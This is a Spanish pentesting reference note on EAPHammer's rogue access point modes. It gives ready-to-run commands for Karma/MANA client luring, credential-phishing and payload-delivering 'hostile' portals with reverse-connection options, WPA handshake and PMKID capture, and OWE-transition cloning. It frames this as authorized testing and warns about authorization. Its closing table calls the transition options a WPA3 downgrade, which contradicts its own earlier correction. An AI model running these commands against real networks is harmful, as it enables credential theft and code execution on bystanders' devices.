---
tags:
  - Wi-Fi/Evil-Twin
  - Tipo/Arsenal
  - Pentesting/Explotacion
Descripción: "Los modos de EAPHammer más allá de 802.1X: portal cautivo y hostil, Karma/MANA, captura de PMKID y el ataque de transición contra WPA3"
Fecha de actualización: 2026-12-16
Nota previa: "[[01 - Ataques a WPA-Enterprise con EAPHammer]]"
Nota siguiente: 
Area: "[[EAPHammer.base|EAPHammer]]"
---

`EAPHammer` es conocida por el ataque a 802.1X, pero cubre también redes PSK y abiertas. <mark style="background: #ADCCFFA6;">Su ventaja frente a herramientas más especializadas es que todo comparte la misma gestión de interfaces y de listas de alcance</mark>, lo que evita el trasiego de configuraciones entre `hostapd`, `dnsmasq` y el resto.

# Karma y MANA

```shell-session
$ sudo ./eaphammer -i wlan1 --auth open --karma
$ sudo ./eaphammer -i wlan1 --auth open --mana --loud
```

| Opción | Efecto |
| ------ | ------ |
| `--karma` | Responde a *probe requests* dirigidas con «esa red soy yo» |
| `--mana` | Construye la PNL de cada cliente y responde de forma dirigida |
| `--loud` | Reemite **todas** las redes conocidas a **todos** los dispositivos |
| `--known-beacons` | Emite balizas de SSID comunes para atraer clientes |
| `--known-ssids-file` | Lista propia de SSID a anunciar |

<mark style="background: #FFB86CA6;">`--loud` es la respuesta al hecho de que los clientes modernos ya casi no emiten *probes* dirigidas</mark>: si el dispositivo no pregunta, se le anuncian todas las redes conocidas y se espera a que reconozca una suya. El coste es un AP anunciando decenas de SSID, que es exactamente la firma que busca la alerta `KARMAOUI` de Kismet. El contexto histórico de por qué Karma se degradó está en [[07 - Karma y MANA]].

`--known-beacons` con una lista de SSID muy comunes (`Starbucks`, `_Free_WiFi`, nombres de operador) funciona como red de arrastre cuando no se conoce el objetivo. En un engagement acotado hay que combinarlo con `--mac-whitelist` para no captar dispositivos ajenos.

# Portal cautivo y portal hostil

```shell-session
$ sudo ./eaphammer -i wlan1 -e Guest-WiFi --auth open --captive-portal
$ sudo ./eaphammer -i wlan1 -e CorpWiFi  --auth open --hostile-portal
```

| Opción | Función |
| ------ | ------- |
| `--captive-portal` | Portal que exige interacción antes de dar salida |
| `--hostile-portal` | Portal que **entrega una carga** en vez de pedir credenciales |
| `--portal-template`, `--list-templates` | Plantillas disponibles |
| `--create-template`, `--delete-template` | Gestión de plantillas propias |
| `--portal-https`, `--portal-cert`, `--portal-priv-key` | Servir el portal por HTTPS |
| `--add-download-form`, `--dl-form-message` | Añadir un formulario de descarga |
| `--payload`, `--payload-generator` | Carga a entregar |
| `--lhost`, `--lport` | Escucha para la conexión de vuelta |

El **portal hostil** es la variante que HTB no cubre: en vez de pedir una contraseña, sirve una descarga —un supuesto "cliente VPN" o "actualización de driver"— que ejecuta código en el equipo del usuario. Convierte un ataque inalámbrico en un acceso a endpoint sin tocar la red.

> [!warning]+ Entregar carga ejecutable exige autorización específica
> Un portal hostil ejecuta código en equipos del cliente. <mark style="background: #FF5582A6;">Eso va mucho más allá del alcance típico de un pentest inalámbrico</mark> y suele necesitar una autorización aparte, con acuerdo sobre qué carga se usa, en qué equipos y cómo se limpia después. Ver el apartado de limpieza en [[11 - Post-explotación y valor para el cliente]].

`--portal-https` merece nota aparte: servir el portal por HTTPS con un certificado propio es más creíble en 2026, cuando los usuarios están acostumbrados al candado — aunque el aviso de certificado no válido puede delatar el ataque si el usuario lo lee.

# Redes PSK: handshake y PMKID

```shell-session
$ sudo ./eaphammer -i wlan1 -e CorpWiFi --auth wpa-psk --capture-wpa-handshakes
$ sudo ./eaphammer -i wlan0 --pmkid --essid CorpWiFi
```

| Opción | Función |
| ------ | ------- |
| `--capture-wpa-handshakes` | Captura handshakes de clientes que intentan asociarse |
| `--psk-capture-file` | Fichero donde guardarlos |
| `--pmkid` | Solicita el PMKID al AP objetivo |

Para captura pura, `hcxdumptool` es más ligero y tiene mejor filtrado — ver [[01 - hcxdumptool]]. La ventaja de hacerlo desde EAPHammer es no cambiar de herramienta cuando ya se tiene el AP falso levantado: el handshake que llega es del tipo `M1M2ROGUE`, y su lectura correcta está en [[02 - El formato 22000 y los message pairs]].

# Ataque de transición contra WPA3

```shell-session
$ sudo ./eaphammer -i wlan1 --transition-ssid CorpWiFi --transition-bssid 9C:9A:03:39:BD:7A
```

| Opción | Función |
| ------ | ------- |
| `--auth owe-transition` | Levanta el par **BSS abierto + BSS OWE oculto** |
| `--transition-ssid` | SSID del BSS abierto gemelo (`owe_transition_ssid`) |
| `--transition-bssid` | BSSID del BSS abierto gemelo (`owe_transition_bssid`) |

> [!danger]+ Esto es **OWE en transición**, no el downgrade de WPA3-SAE
> Se repite mucho que estas opciones automatizan el downgrade de *Dragonblood*. En el código de EAPHammer están definidas dentro de `owe_transition_group`, su ayuda dice *"Only applicable if --auth owe-transition is used"* y acaban en las directivas `owe_transition_bssid` / `owe_transition_ssid` de `hostapd`. <mark style="background: #FF5582A6;">`--auth` no acepta `sae`</mark>: sus seis valores son `open`, `wpa-psk`, `wpa-eap`, `owe`, `owe-transition` y `owe-psk`.
>
> Para el downgrade de WPA3 en modo transición hay que montar un `hostapd` que sólo ofrezca PSK — ver [[05 - WPA3 en modo transición y downgrade]]. Y si lo que se quiere es **degradar** a los clientes de una red OWE, la configuración correcta es `--auth open` **sin** elemento de transición, no `--auth owe-transition`: el razonamiento está en [[10 - OWE en modo transición - el BSSID oculto]].

Lo que `--auth owe-transition` sí hace es **clonar fielmente** un par OWE en transición, con el BSS OWE oculto (`owe_transition_ignore_broadcast_ssid=1`, etiquetado `; cloaking` en su `settings/core/hostapd.ini`). Es útil para interceptar clientes con OWE cuando se quiere que el gemelo cifrado también sea del atacante.

# Configuración persistente

```shell-session
$ sudo ./eaphammer -i wlan1 -e CorpWiFi --auth wpa-eap --creds --save-config engagement.cnf
$ sudo ./eaphammer --manual-config engagement.cnf
```

| Opción | Función |
| ------ | ------- |
| `--save-config` | Guarda la configuración generada y ejecuta |
| `--save-config-only` | Sólo la guarda, sin ejecutar |
| `--manual-config` | Usa un fichero de configuración propio |

`--save-config-only` es útil para dos cosas: revisar exactamente qué `hostapd.conf` genera la herramienta —lo que ayuda a entender qué está haciendo— y **dejar constancia en el informe** de la configuración exacta del AP falso, que es evidencia reproducible del ataque.

# Resumen de modos

| Objetivo | Comando mínimo |
| -------- | -------------- |
| Credenciales 802.1X | `--auth wpa-eap --negotiate weakest --creds` |
| Handshake PSK | `--auth wpa-psk --capture-wpa-handshakes` |
| PMKID | `--pmkid --essid <red>` |
| Phishing de contraseña | `--auth open --captive-portal` |
| Entrega de carga | `--auth open --hostile-portal --payload <fichero>` |
| Suplantar la PNL | `--auth open --mana --loud` |
| Downgrade WPA3 | `--transition-ssid <red> --transition-bssid <mac>` |
| Spraying contra el AP real | `--eap-spray --user-list <f> --password <p>` |
